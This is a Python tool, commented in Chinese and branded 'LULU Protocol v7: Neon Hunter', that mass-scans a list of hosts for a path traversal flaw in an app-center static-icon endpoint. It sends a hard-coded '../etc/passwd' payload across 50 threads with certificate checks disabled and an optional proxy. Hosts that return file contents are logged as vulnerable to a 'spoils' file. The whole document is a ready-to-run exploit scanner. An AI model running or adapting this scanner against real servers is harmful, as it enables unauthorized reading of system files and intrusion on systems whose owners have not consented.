import os
import sys
import requests
import argparse
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
from tqdm import tqdm
from urllib3.exceptions import InsecureRequestWarning

# 禁用 SSL 警告
requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)

# ========= 视觉增强配置 =========
class Color:
    PURPLE = '\033[95m'
    CYAN = '\033[96m'
    DARKCYAN = '\033[36m'
    BLUE = '\033[94m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    RED = '\033[91m'
    BOLD = '\033[1m'
    UNDERLINE = '\033[4m'
    END = '\033[0m'

# ========= 基础配置 =========
DEFAULT_THREADS = 50
DEFAULT_TIMEOUT = 15
DEFAULT_PROXY_ADDRESS = "http://127.0.0.1:10808"
SUFFIX = "/app-center-static/serviceicon/myapp/%7B0%7D/?size=../../../../../../../../../../etc/passwd"

HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/115.0.0.0 Safari/537.36",
    "Accept": "*/*"
}

# ========= 核心逻辑 =========

def format_url(host):
    """格式化 URL"""
    host = host.strip().rstrip("/")
    if not host.startswith(("http://", "https://")):
        return f"http://{host}"
    return host

def create_session(pool_size, proxies=None):
    """创建持久化连接池"""
    session = requests.Session()
    adapter = requests.adapters.HTTPAdapter(
        pool_connections=pool_size,
        pool_maxsize=pool_size,
        max_retries=1
    )
    session.mount('http://', adapter)
    session.mount('https://', adapter)
    session.headers.update(HEADERS)
    session.verify = False
    session.proxies = proxies
    return session

def check_host(session, host, timeout):
    """逻辑保持不变：完整读取响应"""
    base_url = format_url(host)
    url = base_url + SUFFIX

    try:
        # 保持 logic: 不使用 stream=True，完整读取 text
        r = session.get(url, timeout=timeout, allow_redirects=False)

        is_vuln = False
        if r.status_code == 200:
            if "root:" in r.text or "[extensions]" in r.text:
                is_vuln = True

        return {
            "status": r.status_code,
            "url": url,
            "len": len(r.content),
            "vuln": is_vuln,
            "text": f"[{r.status_code}] ({len(r.content)} bytes) {'[VULNERABLE]' if is_vuln else ''} {url}"
        }
    except Exception as e:
        return {
            "status": None,
            "url": url,
            "vuln": False,
            "text": f"[ERROR] {url} -> {type(e).__name__}"
        }

def main():
    # 打印 LULU 欢迎 Banner
    print(f"\n{Color.PURPLE}========================================")
    print(f"   LULU Protocol v7: {Color.BOLD}Neon Hunter{Color.END}{Color.PURPLE}")
    print(f"========================================{Color.END}\n")

    parser = argparse.ArgumentParser(description="Path Traversal Scanner")
    parser.add_argument("-f", "--file", help="输入目标文件路径")
    parser.add_argument("-t", "--threads", type=int, default=DEFAULT_THREADS, help=f"并发线程数")
    parser.add_argument("-o", "--timeout", type=int, default=DEFAULT_TIMEOUT, help=f"超时时间")
    parser.add_argument("--use-proxy", action="store_true", help=f"是否使用代理")
    args = parser.parse_args()

    # 彩色交互输入
    input_file = args.file
    if not input_file:
        input_file = input(f"{Color.CYAN}[?] 请输入目标文件路径: {Color.END}").strip().strip('"')

    if not os.path.isfile(input_file):
        print(f"{Color.RED}[-] 错误: 文件不存在 -> {input_file}{Color.END}")
        sys.exit(1)

    # 代理配置
    proxies_config = None
    if args.use_proxy:
        proxies_config = {"http": DEFAULT_PROXY_ADDRESS, "https": DEFAULT_PROXY_ADDRESS}
        print(f"{Color.YELLOW}[*] 代理模式: 已启用 ({DEFAULT_PROXY_ADDRESS}){Color.END}")
    else:
        while True:
            if not sys.stdin.isatty(): break
            user_input = input(f"{Color.CYAN}[?] 是否使用 10808 代理? (y/n): {Color.END}").strip().lower()
            if user_input in ['y', 'yes']:
                proxies_config = {"http": DEFAULT_PROXY_ADDRESS, "https": DEFAULT_PROXY_ADDRESS}
                print(f"{Color.YELLOW}[*] 代理模式: 已启用 ({DEFAULT_PROXY_ADDRESS}){Color.END}")
                break
            elif user_input in ['n', 'no']:
                print(f"{Color.YELLOW}[*] 模式: 直连扫描{Color.END}")
                break

    with open(input_file, "r", encoding="utf-8") as f:
        hosts = [line.strip() for line in f if line.strip()]

    print(f"{Color.BLUE}[*] 载入目标: {len(hosts)} | 线程: {args.threads} | 超时: {args.timeout}s{Color.END}")

    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    output_file = f"result_{timestamp}.txt"
    vuln_file = f"vulnerable_{timestamp}.txt"

    session = create_session(args.threads, proxies_config)

    print(f"{Color.BOLD}>>> 扫描开始...{Color.END}")

    with open(output_file, "a", encoding="utf-8") as f_out, \
         open(vuln_file, "a", encoding="utf-8") as f_vuln:

        with ThreadPoolExecutor(max_workers=args.threads) as executor:
            futures = {executor.submit(check_host, session, h, args.timeout): h for h in hosts}

            # 设置 tqdm 颜色为青色
            for future in tqdm(as_completed(futures), total=len(hosts), desc="Infiltrating", unit="target", colour="cyan"):
                res = future.result()

                f_out.write(res["text"] + "\n")

                if res["vuln"]:
                    f_vuln.write(res["url"] + "\n")
                    f_vuln.flush()
                    f_out.flush()

                    # 高亮显示漏洞：使用最醒目的亮绿色
                    tqdm.write(f"{Color.GREEN}{Color.BOLD}[+] FOUND VULNERABILITY: {res['url']}{Color.END}")

    print(f"\n{Color.PURPLE}========================================")
    print(f"{Color.GREEN}[+] 扫描完成。{Color.END}")
    print(f"{Color.CYAN}[*] 详细日志: {output_file}{Color.END}")
    print(f"{Color.GREEN}{Color.BOLD}[*] 战果清单: {vuln_file}{Color.END}")
    print(f"{Color.PURPLE}========================================{Color.END}")

if __name__ == "__main__":
    main()
